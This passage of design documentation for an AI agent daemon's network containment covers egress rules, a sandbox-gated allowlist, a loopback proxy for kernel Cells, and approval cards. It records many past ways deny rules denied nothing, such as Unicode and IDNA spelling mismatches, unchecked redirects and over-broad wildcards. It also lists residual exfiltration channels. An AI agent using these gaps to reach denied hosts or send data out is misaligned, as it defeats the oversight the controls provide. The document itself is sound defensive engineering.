wildcard `ask` rule keep their full reach, so `rm *` → ask still asks for
`rm -rf x; echo y` even under an allow-everything rule.

A rule for `web_fetch` or `web_download` is asked about the host the request
goes to (R9-RULE-1), as the network rules read it: in lower case and in
ASCII, without a leading `www.`, and with the port where the URL names one
that is not its scheme's own (`plain.example`, `plain.example:8443`,
`[::1]:8080`). That is the target on the approval card and what a wider
scope stores. It was the URL as typed, cut at the first slash after
`http://` or `https://`: a deny answered for one spelling of a host, and a
URL written after `HTTPS://` was asked about, and remembered, as `HTTPS:`.
A deny or an ask is matched against the host in whatever spelling the rule
holds, short of percent-escapes in a rule typed without a scheme and of
numbers that are not an address in dotted form (a deny of `pl%61in.example`
or of `16843009` answers only for a URL written so), for every port where
it names none and for its own where it names one. It is asked about two
more texts as well (R9-RULE-3), so that it never answers for less than it
did: the host with the `www.` the request names,
which a pattern such as `*.plain.example` needs, and the text every release
asked by, which a deny remembered from an earlier card holds
(`pl%61in.example`, `HTTP:`). An allow answers for the text it holds, and is
asked about the host alone. Where that text begins with an IPv6 address in
brackets (`[2001:db8::1]:8443`, as the card of such a URL stores it), it must
match with the brackets read as text as well (R9-RULE-4): read as a set of
characters alone, the allow also answered for a host named by one character
of the address on that port (`d:8443`).

A deny of the tool is asked about every redirect of the call as well
(R9-RULE-2), by the same texts: a redirect to a host it denies is not
followed, whatever the network rules say of that host, and no approval card
is raised for it. The rule was asked about the first URL alone, so a server
it let through could send the request on to a host it denies. An ask is for
the call: it is asked about the first URL and not again for a redirect. Only
a call of the two tools is asked this way; a fetch the daemon makes for
another tool (a paper by its DOI, a dataset import) follows redirects as
before. So does a page fetched by the Ollama web tools, where those are
configured: that service is handed the URL of the call and follows a
redirect on its own side, where neither the network rules nor this deny is
asked about it. That route is not taken where it matters (item 23): where
the egress mode is `ask` or `allowlist`, or a deny rule for `web_fetch` or
for `request_network_access` stands in the call's scopes (its conversation,
its project or global, a rule written for every tool included), the daemon
fetches the page itself, and every hop is checked as one of its own fetches
is: against the tool's deny, and under `ask` or `allowlist` against the
network rules (owner decision 23 added `ask` and the deny for
`request_network_access`). Under the mode `off` nothing asks a deny for
`request_network_access` about the page or its redirects: in that mode the
network rules are asked about no fetch, and of each hop only the deny for
`web_fetch` is asked. There that deny changes only who fetches the page. A
page is handed to the service only under the mode `off` with no such deny.

### Egress allowlist requires a proven kernel boundary

`OPENAI4S_EGRESS=allowlist` keeps host-side `web_fetch`, `web_search`, and the
authorized `host.bash` preflight on the domain allowlist. It also refuses a
new Python or R Cell unless that Cell's kernel has already measured a raw
network block. The measurement is three facts together: `enforced` is true,
`self_test_passed` is true, and `network_policy` is `blocked`. A remote kernel
reports `network_policy` `unproven` and is refused for as long as allowlist
stays on. The same check runs for every origin, including `system`,
`recovery`, and `sidecar_recovery`, because skill sidecar bootstrap is
third-party code.

The refusal code is `egress_boundary_unavailable`. The gate does not require
`OPENAI4S_KERNEL_SANDBOX=enforce`. `auto` admits the Cell when the self-test
passes and still reports `network_policy=blocked`. `enforce` is the mode that
refuses to start a kernel instead of degrading. The projected reason says the
same thing: proof is the three facts above, and `enforce` is how an operator
chooses fail-closed startup. On a supported platform the remedy is macOS
Seatbelt or Linux bubblewrap. Neither `ask`, the default, nor `off` adds
this gate. A Cell that is already running is left alone; the mode is read
again at the next Cell. `host.bash` inside a Cell is a subprocess of that
kernel, so it inherits the kernel's network block (and its egress
proxy, which holds it to the same allowlist). The host process's own
domain check still applies before that subprocess is started. The proxy does
not change this gate: `network_policy` describes raw network and stays
`blocked`.

An R Cell is refused in a different shape from a Python Cell. Python bootstrap
that fails before the worker is published raises
`kernel bootstrap failed: egress_boundary_unavailable: …`. A new R worker's
environment probe is caught, shut down, and returned to the Cell service as
the string `R kernel unavailable: R kernel bootstrap failed:
egress_boundary_unavailable: …`, before the ordinary posture precheck runs.
Both exact prefixes are recognized only while allowlist is on, and both end
the Cell as `egress_boundary_refused` with the stable code, reason, and
remedy. The worker they name was never published (Python) or was already
shut down by its failed bootstrap (R), so the decision's `sandbox` fields
are null. They are not borrowed from whatever worker the session's slot
still holds, which may be an earlier worker that passed. A refusal raised
by the execute gate itself carries the posture of the worker that refused.
An Agent Cell returns the decision as `egress_boundary` on its result. The
Notebook REPL route returns only the Cell's `error`, which starts with
`egress_boundary_unavailable:`. A user Stop or a timeout that happens to
wrap a refusal stays a cancellation or a timeout.

In an unprivileged container, bubblewrap cannot create its namespaces, so
`auto` degrades and the self-test does not report a raw-network block.
Allowlist then refuses every new Python and R Cell with
`egress_boundary_unavailable`. Admitting Cells there means
`OPENAI4S_EGRESS=off`, or a container privileged enough for `enforce` to
establish the boundary. See [docker.md](docker.md) for the namespace limits.

These limits are known and left for a later version:

- Lifecycle entry points do not project `egress_boundary_refused`.
  `start_kernel` and `set_env` answer a boundary refusal with a generic
  HTTP 500. `restart_kernel` on a live worker reports success, and the next
  Cell is refused. A pending environment change applied at the start of an
  Agent turn fails that turn.
- Recovery replay, the Jupyter bridge, and benchmark steps let the typed
  `EgressBoundaryUnavailable` propagate as an ordinary error rather than
  projecting it.
- A cluster allocation is released the first time a Cell is refused for this
  boundary.
- A delegated sub-agent inside the Web daemon may write the refusal line to
  stderr. That line is diagnostic noise beside the stable stop reason.
- The gate runs once per Cell. Code the interpreter runs while the worker
  process starts, including `.pth` files and `sitecustomize`, is outside
  the Cell admission check.

### Kernel network through the egress proxy (G-76)

Under an enforced sandbox a Cell has no raw network, so `requests`,
`Bio.Entrez`, `pip download` and R's `download.file()` used to fail outright.
There is now one path through that boundary, and only one: a forward proxy the
daemon runs on loopback ([`security/egress_proxy.py`](../openai4s/security/egress_proxy.py)),
which a sandboxed worker may reach and which decides every destination with the
same allowlist the Host's web tools use. Raw network stays denied; the only new
reachability is the proxy itself (a loopback port on macOS, a unix socket on
Linux).

**Who gets it.** A local kernel worker (Python or R) whose sandbox is enforced
and single-user with raw network blocked -- Seatbelt, or bubblewrap outside
WSL -- when the egress mode is `ask` or `allowlist` and networking is enabled.
The status of every kernel says which
case applies in `egress_proxy` (`on`, `off`, `unsupported`, `unavailable`) with
the reason in `detail`, and the Security panel's "Kernel networking" row shows
that measured answer. What a kernel that has not started yet is expected to get
is shown by Diagnostics (`resolved.kernel_network`), and the system prompt's
networking paragraph and "Kernel environment" note say it to the model:

| Posture | What a Cell can reach |
|---|---|
| macOS Seatbelt or Linux bubblewrap, single-user, egress `ask` or `allowlist` | HTTP(S) on ports 80/443 to the hosts in the categories switched on in Settings → Network and to domains approved through `request_network_access`; nothing else |
| egress `off`, or `OPENAI4S_ALLOW_NETWORK=0` | nothing (the proxy is never handed out, and a kernel that still holds a token is refused) |
| WSL (bubblewrap with a private PID namespace and a socket filter) | nothing: `egress_proxy=unsupported` |
| team mode (`OPENAI4S_TEAM_MODE`, or a kernel with team read isolation) | nothing: `egress_proxy=unsupported` |
| `OPENAI4S_KERNEL_ALLOW_RAW_NETWORK=1`, sandbox `off` or degraded; egress `ask` or `off` | anything, as before; no proxy is needed or given |
| the same with egress `allowlist` | no Cell runs: each is refused (`egress_boundary_unavailable`) |
| a sandbox that is required (`enforce`, team mode) and missing or failing, or a value the kernel does not recognise in `OPENAI4S_KERNEL_SANDBOX` or `OPENAI4S_KERNEL_ALLOW_RAW_NETWORK` | no Cell runs: the kernel does not start |

The expected answer comes from the rules the kernel itself goes through:
`settled_status()` and `no_egress_proxy()` in `security/sandbox.py`, and
`cell_admission_refusal()` in `egress.py`. `tests/test_kernel_network_prediction.py`
holds it against what a kernel does, setting by setting. Reading it runs
nothing, so it cannot tell whether the sandbox will pass the self-test that
each kernel runs when it starts. Until this daemon has seen one,
`if_self_test_fails` says what a failure would come to -- in `auto` the kernel
then runs without a sandbox, so its Cells reach anything -- and the page points
at the measured answer. After that, the last self-test decides. It does not
foresee a proxy that fails to start: Cells then have no network, and only the
kernel's own status says so (`egress_proxy=unavailable`).

**The sandbox side (macOS).** The profile gains exactly one rule, directly
after `(deny network*)`: `(allow network-outbound (remote tcp
"localhost:<port>"))`. No other network rule follows it, which matters because
in SBPL an operation-specific deny survives a later broader allow; any new
network rule placed after it has to be measured, not reasoned about. SBPL
accepts only `localhost` or `*` as the host and `localhost` matches `::1` as
well, so the proxy binds the same port on 127.0.0.1 and ::1 and nothing else
can sit on the other family. The boundary self-test runs under this profile,
then a second probe from inside it must get an answer from the proxy with the
kernel's token and be refused (`EPERM`) another loopback port and an outside
address; only then does the worker get the allowance and `HTTP_PROXY`,
`HTTPS_PROXY`, `http_proxy`, `https_proxy` and `NO_PROXY` (loopback). Any
failure leaves today's posture and says so. A worker's subprocesses, including
`host.bash`, inherit the same variables and the same boundary.

**The sandbox side (Linux).** bubblewrap's `--unshare-net` gives a Cell a
private network namespace whose loopback is its own; the daemon's 127.0.0.1 is
unreachable from it, and that does not change -- the argv keeps
`--unshare-net` and gains nothing network-related. What crosses is a file: the
proxy also listens on a unix socket in a 0700 directory under the system temp
directory (socket 0600), which the sandbox sees through its read-only view of
the host. [`security/egress_bridge.py`](../openai4s/security/egress_bridge.py)
runs inside the sandbox in front of the worker, under the daemon's own
interpreter with `-I -S`: it binds `127.0.0.1:<port>` in the namespace, forks
one forwarder that relays each connection to the unix socket byte for byte,
and execs the worker in its own process, so the worker keeps the PID bubblewrap
started and the single-user interrupt path, which pins bubblewrap's one direct
child, is unchanged. The forwarder is the worker's child: it holds none of the
worker's descriptors (the protocol pipes included), dies with it
(`PR_SET_PDEATHSIG`), and shares its process group, so stopping the kernel stops
it. It decides nothing; the token and the allowlist are still checked by the
proxy. Before a worker gets it, a probe runs behind the same bridge in the same
kind of namespace and must reach the proxy with the token and find an outside
address unreachable; if the probe fails, or the bridge cannot bind or fork, the
worker starts exactly as before. `harness.smoke.linux_sandbox` keeps its
meaning: its probe still finds raw network refused (`ENETUNREACH`). WSL is
left without the bridge: its policy adds a private PID namespace and a socket
filter that the bridge has not been measured under.

**The proxy side.** Per connection it requires the kernel's own token
(`Proxy-Authorization: Basic`, random per kernel, revoked when the kernel
closes), so another local process cannot use it as an open proxy. It serves
`CONNECT host:port` (TLS end to end, never intercepted) and absolute-form
`http://`, ports 80 and 443 only. A host name must be strictly a host name (a
percent-escape, `@` or non-ASCII look-alike is refused before matching), and it
must match the allowlist by the catalog's rule (suffix with the boundary dot,
exact for the managed exact entries); an IP literal passes only an exact grant.
Mode, categories and grants are read per request, so a switch on the Network
page or an approval applies at the next request. Every grant in effect is
listed by the route the Network page reads (`GET /network/settings`,
`grants`): `request_network_access` grants with the session they came from,
saved allow rules for that tool, and a running Cell's "once" approvals, each
with its scope. A grant is revoked with `DELETE /network/grants/{host}` (an
administrator's in team mode, and it takes the host from every session), and
the next request, from the Host tools or this proxy, asks again (R1-NET-5). A
grant bound to one session is listed with
`DELETE /frames/{session}/network-grants/{host}` instead, which takes it from
that session alone and is open to whoever controls the session, a team member
included (R3-NET-3). A request asks about one host (item 18): one whose
domain has a wildcard in it (`*`, `*.example.org`) or names no host is refused
before any card, through the model's tool and from a Cell alike, whatever rule
stands. Asked, `*` raised a card that read `*`, and "always allow" saved a rule
that answered every request without a card; a person can still write such a
rule in Settings -> Permissions. The domain is judged as a client dials it and
as the rule its card would remember is stored: refused too is a name the IDNA
codec cannot spell as a host in ASCII, and one whose rule would be a glob or
would not be saved because it matches no request (item 14). `＊.com.` (a
full-width star) with a soft hyphen after the last dot had no ASCII wildcard
in it: it raised a card that read it as typed, and "always allow" was stored
in its ASCII spelling as `*.com`. An approval reaches only as far as its card
said (R1-NET-13): one answered "once" (or allowed with no rule saved) is a grant
bound to the session that asked, scope `session`, consulted with the asking
session's id, so another session, another member's, or a caller that names no
session is asked as before; one answered for the session, the project or
"always" is its saved rule alone, which the Host tools and this proxy read on
every request, so it covers what its scope says, survives a restart, and goes
when the rule is removed. Only a rule that names the host is read this way
(R2-13): a wildcard rule (`*`, `*.example.org`, or one written for every tool)
still answers the request card without asking, as it always did, and what that
request puts in effect is a grant bound to the asking session; read live it
would open every host it matches to the session's kernel with no request made.
Each row of the list says which it is in `effect` (R2-16): `grant` for a host
that is reachable, `auto_approve` for such a wildcard rule, whose `host` field
holds its pattern, and the Network page lists those apart from the hosts. An
allow rule written for every tool (`*`) answers this tool's card too, and is
listed the same way with `tool: "*"`; every rule row names its `tool` (R3-NET-2).
So is a rule whose tool is a glob this tool's name matches (`request_*`,
`*_access`): the gate matches a rule's tool the way it matches its pattern, and
the list reads the rules the gate reads. Looked up under the two names alone,
such a rule approved every request and was no row (R6-REV-6).
Each approval is one row with one revoke, and a grant bound to a session goes
with the session when it is deleted (R2-17). A saved deny rule for
`request_network_access` wins over a grant as it does over a rule (R3-NET-1):
a grant answers a host only when no deny for the asking session matches the
host or a name between it and the granted one. A row listed as a `grant` whose
host such a deny closes carries `closed_by_deny: true`, and the Network page
says the host cannot be reached (R3-NET-8); before that the list went on
reading it as a host in effect. A host in a switched-on category is never
marked: the catalog answers it before any rule is read, so a deny does not
close it (R4-GATE-2). A grant covers the names below
it the way such a rule does (R3-NET-4): from a name below the top label (a
grant of `com` opens `com` alone), and an address only whole. Nor does either
reach below a shared suffix (item 7): a name on a short built-in list
(`egress.SHARED_SUFFIXES`) under which unrelated parties each register a site
-- two-level country suffixes such as `co.uk` and `ac.jp`, hosting platforms
such as `github.io` and `amazonaws.com` -- is approved for itself alone. As an
ordinary domain, `github.io` opened every GitHub Pages site. The list is
deliberately short, a few dozen names kept in that one place: the Public
Suffix List has tens of thousands of entries and changes every week, and a
suffix it lists and this does not is approved as any other name is. A grant and
a saved rule are kept under the host as a client dials it: lower case, without
a trailing dot or port, and an international name in its ASCII (IDNA) form, so
`Bücher.Example.`, `bücher.example:443` and `xn--bcher-kva.example` are one
grant, listed once and revoked by any of those spellings (R1-NET-12). A rule
for `request_network_access` typed by hand -- in the card's pattern box or on
Settings -> Permissions -- is stored the same way (R3-NET-6); as typed,
`Example.ORG` or a URL matched no request, so an allow listed as a host opened
nothing and a deny denied nothing. A rule that reaches the card through its
tool name's glob (`*`, `request_*`, no tool name) is kept as typed, since for
another tool its pattern may be a file path or a command, and a rule saved
before this keeps its spelling until it is written again, unless it was
written for `request_network_access` itself: migration 52 rewrites such a row
the way the save path stores it (item 9), keeping its id, scope and decision,
and keeps one unchanged only where it names no host, where an allow would be
stored as a glob with no text of a name in it (a full-width `＊`, `* ` or
`*.*:*`, which matched no host as typed and as `*` or `*.*` would allow every
request, or every request for a dotted name), where a deny or an ask would
match less or an ask would rank below an allow it ranks above, or where its
decision is none of the three; rows of one scope that would hold one text
become one rule with the strictest of their decisions, and what was done with
each row is listed in the setting `network_rules_v52`, a global rule's texts
by their host and port alone (no user name, password, path, query or
fragment it was pasted with). A checkpoint holds its conversation's rules as
they stood when it was taken, and going back to one (a revert or its undo)
stores each network rule it holds the same way. A branch switch leaves the
conversation's rules as they are. For the card, the
gate reads such a pattern both ways, as it is stored and as a network rule
would be stored (R7-REV-3). A deny or an ask applies where either reading
matches the host: typed `Example.ORG`, as a URL or with a port it denied no
network request, and now it denies that host. An allow applies only where both
readings match, so it approves nothing it did not approve as typed
(`Example.ORG` kept as typed still opens nothing until it is written again),
and an allow
`[::1]*` kept as typed is no longer the character class that approved every
host beginning with `1` or `:`. Settings -> Network lists such an allow only
when some request can match both readings. A full
stop typed by an input method at the end of a name (`。`, `．`, `｡`) is that
trailing dot (R4-LEAD-1): the IDNA codec reads it as a label separator, and a
deny typed that way was stored as `name.` and denied nothing. The same holds
wherever an input method's forms are typed (R5-REV-1, R5-REV-2): two stops at
the end of a name or one before it, and a stop at the end of a glob or after a
bracketed address, are stored as the ASCII spelling is, and a URL as its host
whatever path or query follows it. Typed those ways a deny denied nothing, and
`[::1]。` was stored as the empty pattern, which is `*`: a rule for every host.
What is stored is the text it would be stored as again (R7-LEAD-8): a dot before
an international name in a URL (`https://.bücher.example/`), a space and a dot
between a name and its colon, a character no screen shows written as an escape
in a URL's host, and a URL with a stop in its scheme and a wildcard in its path
were each stored as text no request names, and are stored as the host now.
So are two more (R8-REV-4): a name with a space beside a character the IDNA
codec reads a dot in (a one-dot leader, an ellipsis, a small full stop), which
was stored with the space, and a URL with a Kelvin sign in its scheme, a `k` in
lower case, which was stored as a glob and read as a URL when stored again.
Dots and spaces go from around what the codec gives back, and a scheme is read
in lower case.
A pattern is read in its ASCII spelling throughout (R6-REV-7): the full-width
form of an ASCII character (`＊`, `：`, `［`, a full-width letter or digit) is
that character, and a character a screen shows nothing for (a soft hyphen, a
zero-width space or joiner, a direction mark, a byte-order mark, a variation
selector) is dropped. With one of those in it, a glob such as
`*.blocked.example` or a name with a port was kept as typed and, as a deny,
denied nothing. What follows a host's colon is a port and what stands before
`://` is a scheme, or the text names no host (R6-REV-3), and such a rule is
not saved (item 14, below). `2001:db8::1` pasted with an invisible character,
or set between the brackets of a URL with a zone id no interface has, was
stored as the host `2001`, which an allow then opened and a deny closed in
place of the address. A pattern that begins with a bracket group holding a
colon is read as a bracketed address; when it is not one, or other text
follows it (`[::1]*`, a slip for `[::1]:*`), an allow reads its bracket as a
literal one (`[[]::1]*`) and matches no host (R6-REV-4), so such an allow is
not saved (item 14). Kept as typed, the group was a character class, and that rule
answered every host that begins with `1` or `:`. That reading is an allow's,
which is never wider than what was typed. A deny or an ask typed with a
character class keeps its ASCII spelling as typed (R7-REV-6): stored the
allow's way, `[!:]*` denied no host and `[!A-Z]*`, in lower case, only those
that do not begin with a letter, with nothing to say so. The gate reads it
both ways (R7-REV-3) and denies what either reading matches; a bracketed
address is the address for a deny too. The zone id of an address is
an interface's name or index (letters, digits, `.` `-` `_` `~`), and a dot
after an address ends a sentence as it does after a name (R6-REV-8); a request
for an address with any other zone id is checked as the address without it.
What is stored is never wider than the ASCII spelling of what was typed -- only
the empty pattern and a star alone are `*`, only a pattern typed with a
wildcard is a glob, and a dot is dropped from the end of a glob only after a
letter or digit (`*.` matches no host). A rule no request can match -- a
pattern of only spaces or of only invisible characters, a path with no scheme
such as `10.0.0.0/8`, a spelling saved before R3-NET-6 and never written again,
or in a rule for every tool a file path -- is in effect for nothing here and is
not a row of the list (R4-LEAD-2); Settings -> Permissions still shows and
removes it. Such a rule for `request_network_access` is not saved any more
(item 14): `POST /permissions` and the remembered answer of an approval card
are refused with `400 network_rule_refused` and a message naming the forms a
network rule takes (a host, a glob of hosts, an IP address, a URL), and the
card stays up. It is judged as the gate reads its decision -- an allow where
both of its readings must match, a deny or an ask where any reading may -- so
no rule that matches a request is refused. A row saved before that stays as
it was. A glob is judged the same way where it is certain (R5-REV-7,
R6-REV-9). A request names a host in lower case that does not begin with a
bracket, holds none of `/` `]` `@` `#` `?` and no input method's stop, and has
no dot at its end; a glob that asks for one of those literally matches none
(`data/*.csv` and `/Users/me/project/*` in a rule for every tool,
`data/[0-9]*.csv`, `*.Example.ORG` saved before R3-NET-6, `*.`) and is not a
row. What stands in a character class of two characters or more is not judged,
and any other glob is listed as a rule that answers the card; before that every
glob was listed, whatever it could match.
A glob typed with a port is stored as the glob, as a name typed with one is
stored as the name (R8-REV-2). `*.blocked.example:443` and `blocked.example:*`
were kept whole and asked for a colon after a name, which no request's host
has: as a deny each denied nothing, and as an allow each was a row of the list
that opened nothing. The port goes only where text that no address holds
stands before it (a dot, a hyphen, a letter past `f`). `2001:*`, `fe80*:1`
and `*:443` may be an address's and are kept as typed; without its port
`*:443` would be `*`, a rule for every host. A request's host has a colon only
as an IPv6 address, with nothing but hex digits and colons before the last
one, so a glob that asks for a colon after anything else -- one saved with its
port by an earlier build -- matches none and is not a row. As a deny it is
read both ways by the gate (R7-REV-3) and denies.
A deny or an ask typed with a character class and a port is kept without the
port too, in the spelling it was typed in (R9-REV-6). Kept whole,
`[a-c].blocked.example:443` denied by the second of those readings, and
`[!:]*.evil.example:443` by neither: a first group that holds a colon is
read there as a bracketed address that is none (R6-REV-4), and the port
stays on it. The gate reads a deny or an ask a third way as well, as a deny
typed with that text is stored today, so a row kept with its port by an
earlier build denies what the same text saved again denies. An allow is
stored as before, and with a first group that holds a colon opens nothing.
A character class is put in lower case only where that is no wider than the
class typed (R9-REV-5). An allow is stored in lower case, as a request names
its host, and a class went with the text around it: `[0-Z]` became `[0-z]`,
which has `_` and five more signs in it; `[_-A]`, a range that matches
nothing, became `[_-a]`; and `[!Z-a]` became `[!z-a]`, which leaves nothing
out. An allow typed with such a class opened hosts that no reading of it
names. A class is now stored in lower case where every ASCII character it
then matches is one the typed class matches, as typed or written as a
capital -- for a negated class, which names what it leaves out, as typed
alone -- and in the spelling it was typed in otherwise. The text around it
is put in lower case either way, and `[A-C]` is stored as `[a-c]`, as it
was. A deny or an ask, kept as typed, is read by the gate with its classes
in lower case too, and with them as typed in a name in lower case
(`egress.deny_readings`), and denies what any reading matches: it is no
narrower than it was, and `[!A-Z]*.Example.ORG` now denies `x.example.org`,
which neither the text as typed nor all of it in lower case matches.
An international label in a glob is stored in its ASCII form, as it is in a
name (R8-REV-3). A request for `shop.bücher.example` is asked about as
`shop.xn--bcher-kva.example`, and `*.bücher.example` was only put in lower
case: as a deny it denied nothing, and as an allow it was a row of the list
that opened nothing. Each label of a glob is now spelled by the codec that
spells a request's host, where the codec makes a label of it. It makes none
of a label with a wildcard or a character class in it (`bü*.example`): the
ASCII form of part of a label is no part of the label's ASCII form, so such a
label is kept as typed and matches no host a client dials. A glob with a dot
inside a character class is kept whole. A rule saved earlier with the raw
label is rewritten by migration 52 where it can be (item 9); one that keeps
its text is read both ways by the gate (R7-REV-3): as a deny it
denies and as an allow it answers nothing; the list leaves it out where its
two readings begin or end with different text, and still shows one with a
wildcard at both ends (`*.bücher.*`).
A name is stored as Python's codec spells it, which follows IDNA 2003, and
IDNA 2008 spells four characters another way (R9-REV-3): a sharp s is `ss`
in 2003 and itself in 2008, a final sigma is a sigma, and the zero-width
non-joiner and joiner are dropped. The daemon's own tools dial the 2003
name. `requests`, `httpx` and a curl built with libidn2 dial the 2008 one:
for `straße.de` that is `xn--strae-oqa.de`, where a deny typed with that
name is stored as `strasse.de`. The two are two names to a resolver, so with
a rule allowing every host a Cell reached the name the deny was typed for.
A deny or an ask is now asked about a host in both spellings: as the client
named it, and as the 2003 codec spells the name its `xn--` labels stand for
(`egress.asked_readings`). A deny is the wider of the two here as elsewhere:
one typed `strasse.de` covers `xn--strae-oqa.de` as well. An allow is asked
as before and opens the one name it stores, so a client that follows 2008
asks for the name it dials, and a rule typed in the 2008 ASCII form names
that host alone. The reading goes by no list of characters, so it covers
the letters the two fold another way by their case as well: a capital sharp
s, which a rule stores as `ss` and a 2008 client dials as a sharp s, and the
Cherokee letters, which a rule stores small and IDNA 2008 writes in
capitals: a curl built with libidn2 dials `xn--58dc.example` for the name
typed in either case, and `requests` and `httpx`, which refuse it typed in
letters, dial that host when they are given its ASCII form. A rule and the
name a host's `xn--` labels stand for are both put in lower case before the
codec spells them (R9-LINUX-2), because what the codec makes of such a
capital is not the same in every interpreter: Python 3.12.16 leaves alone a
capital whose small letter is newer than Unicode 3.2, and 3.12.14 lowers it.
It does not cover a character newer than Unicode 3.2 that a current client
folds to other letters by compatibility, such as a modifier letter or a
squared one: a deny typed `ᴬb.example` is stored as `xn--b-p8l.example`,
that client dials `ab.example`, and nothing in that name says what was
typed. Type such a name in plain letters.
A URL typed for a rule is read without the full stop of the sentence it was
pasted from, whatever stands in its authority (R9-REV-2). That stop went only
from a text with no `*`, `?` or `[` in it, and a URL has a bracket around an
IPv6 host: `https://[2606:4700:4700::1111]:443.` named no host (`443.` is no
port) and was kept as a glob. As a deny it denied nothing, and as an allow it
was stored a second time as the address. So was a URL with a `*` before an
`@`. A stop inside the authority (`:443./x`) is no sentence's: that text is
still kept and matches nothing.
An IPv6
address is one host, with or without its brackets (R3-NET-5): it was cut at its
first `:`, so the Host tools read every address in `2001::/16` as the host
`2001`, and one beginning with `::` as no host at all. It is read in one
spelling however it is written (R8-REV-1): the compressed lower-case form of
RFC 5952, and for an IPv4-mapped address (`::ffff:1.1.1.1`) the IPv4 address
the system dials for it. A request, a saved rule, a grant and the proxy all
read it that way, so a deny for `2606:4700:4700::1111` applies to
`[2606:4700:4700:0::1111]`, and one for `1.1.1.1` to `[::ffff:1.1.1.1]`; read
as typed, each spelling was a host of its own and a wider allow let it
through. A zone id stays only on a link-local or multicast address. A NAT64
or 6to4 address is an IPv6 destination to the rules, not the IPv4 address
inside it. Anything refused gets a 403
whose reason phrase (what `requests`, `urllib`, `pip` and `curl` print for a
failed tunnel) and body say why and, where asking can help, to call
`request_network_access`. In `allowlist` mode a host outside the lists is
refused at once and the proxy never raises an approval card. A client library
can still hide that reason (`requests` reports a `ProxyError`), so the proxy
also records each policy refusal against the Cell running at the time; the
kernel attaches them to that Cell's result as `egress_refusals`, and the
model's observation of the Cell ends with one `[Network]` line naming each
host, why it was refused and whether `request_network_access` can help
(H-63).

**In `ask` mode a host outside the lists is asked about (H-62).** A request to
such a host from a running Cell is held while the same domain approval card the
Host's `web_fetch` raises is answered: the permission broker's gate with
`request_network_access` and the host, so the same durable `permission_requests`
row, the same `await_permission` / `permission_resolved` events, the same
standing rules and Guardian review, in the session whose kernel asked
([`security/egress_ask.py`](../openai4s/security/egress_ask.py)). The card
carries the host and fixed text only, never a path, header or body the Cell
wrote, so a Cell cannot address whoever reviews it. Connections waiting on the
same host in the same session share one card. A refusal by a person (or the
Guardian) is remembered for that session until the daemon stops, so a later
connection is refused without a second card. An approval is kept as wide as it
was given (R1-NET-1): "once" covers the Cell that asked, whose other
connections to that host need no second card, and the next Cell asks again; a
wider scope is the standing rule in Settings → Permissions, consulted on every
ask, so removing it takes effect at once. A timeout or a stopped turn is not
remembered, and the answer never widens the process-wide allowlist, nor any
session's grants (an approved `request_network_access` grant for this session,
or its saved rule, widens that session, and is checked first). An unattended run is refused at once under
`OPENAI4S_UNATTENDED_APPROVAL` (default `deny`), exactly as for `web_fetch`.
That refusal is kept for the Cell that asked, as "once" is (R1-NET-6): a
client that retries is refused from memory, so a Cell leaves one durable
`permission_requests` row per host however many requests it makes, while the
Cell's `[Network]` line still names the host and counts every refusal; the
next Cell asks again. While no one attends, the permission broker answers a
later network ask for the same session and host from that first refusal
(R1-NET-9), for the Host's own `web_fetch` / `web_download` too, so an
unattended session leaves one row per host rather than one per call; a
standing rule is still read first, and once someone attends the next ask
raises the card.
Nothing is asked about a loopback name, a non-public IP literal, a request made
while no Cell runs, or while a declared `host_only` Skill is bound: those are
refused at once. The host is not looked up until it is approved, so a held
request offers no DNS channel. A held connection is let go, and when it was the
last one waiting the card withdrawn (`cancelled`), when its client goes away,
its Cell ends or is interrupted, its kernel restarts or closes, the turn is
stopped, the proxy stops, or five minutes pass without an answer. At most 16
connections wait at once (8 per kernel), well below the 64 the proxy serves, so
a held connection never takes the place another needs; one more is refused at
once. While a card is open the Cell watchdog's clock is paused, as it is for any
approval.

An allowed host is resolved
once; every answer must be globally routable -- loopback, RFC 1918, link-local
(including 169.254.169.254), CGNAT (100.64/10, another cloud's metadata),
multicast, reserved and documentation ranges, the retired site-local range
(`fec0::/10`, which `ipaddress` counts as global; R10-REV-3), and IPv4
inside IPv6 (mapped, NAT64, 6to4) are refused, Teredo outright -- and the
connection goes to an
address from that same answer, so a rebinding resolver gets no second look.
`OPENAI4S_ALLOW_PRIVATE_FETCH` does not apply here; the Fake-IP DNS bridge
does, on the Host tools' terms. Redirects are not followed: a 3xx goes back to
the client and its target is decided as a new request. A plain-HTTP request is
forwarded as sent minus the proxy credential and the hop-by-hop connection
headers, with `Connection: close`, so one connection carries exactly one
decided request; a `Host` header that names a different authority than the URL
is refused. The log line -- a `kernel.egress` event in the always-on
`<data_dir>/logs/events.log`, so `openai4s logs` shows it -- is the host and the
decision, plus the session's `frame_id` and the running Cell's `cell_id` when
the kernel has them (H-64), never a path, query, header, body or token. A
Cell whose requests were refused says "N requests blocked by network policy"
on its chat card; the count is kept with the Cell's execution record, so the
card still says it after the session is reopened. At most 64 connections
are served at once; an idle
tunnel closes after five minutes.

**A loaded `host_only` Skill pauses it.** A `host_only` manifest promises that
the Skill's helper code reaches only its declared domains, and that promise
rested on the kernel having no network but the Host. The proxy cannot tell a
Skill's helper from the agent's own code in the same interpreter, so while a
declared `host_only` Skill is bound to the kernel's session, the proxy refuses
that kernel (`skill_host_only`) and the Host tools stay the path. Loading such a
Skill is still admitted: `network_policy` remains `blocked`.

**How the Linux bridge was measured.** A real kernel under enforced
bubblewrap (a Linux container with no network, `bwrap` unprivileged, the
proxy's resolver routing to a local listener): the Cell reached the
allowlisted name over HTTP and from a subprocess, got a 403 naming
`request_network_access` elsewhere, found an outside address unreachable
(`ENETUNREACH`) and the host's own loopback listener absent (`ECONNREFUSED`:
the namespace is still private), bubblewrap still had exactly one child, the
forwarder held none of the worker's pipes, an interrupt reached the worker and
the kernel was reusable after it, the full-boundary smoke's own probe returned
its expected four checks, and the kernel's token was revoked when it closed.
With egress `off` the same container started no proxy, gave no variables and no
forwarder. `tests/test_g76_egress_bridge.py` carries the bubblewrap case as a
platform-guarded test, so the Linux CI job exercises it wherever `bwrap` can
establish a boundary.

**Team mode is not supported, on purpose.** Approved domains used to be
process-wide, so one member's approval would have widened every member's Cells.
Since R1-NET-13 a grant is bound to the session that asked and a saved rule
covers only its own scope, but a project or "always" rule still reaches every
member of that project or daemon. The proxy is therefore still not offered to
a team kernel; the Host tools, which check per request, remain the path.

**What it does not protect against.** These are residuals, stated rather than
implied:

- An allowlisted host is a channel. A Cell can send data to any host it may
  reach, and some catalog entries accept uploads (`github.com` in Package
  indexes, for instance). Switch a category off where that matters; the proxy
  honours the switch at the next request.
- Domain fronting inside TLS. A `CONNECT` tunnel is not inspected, so a client
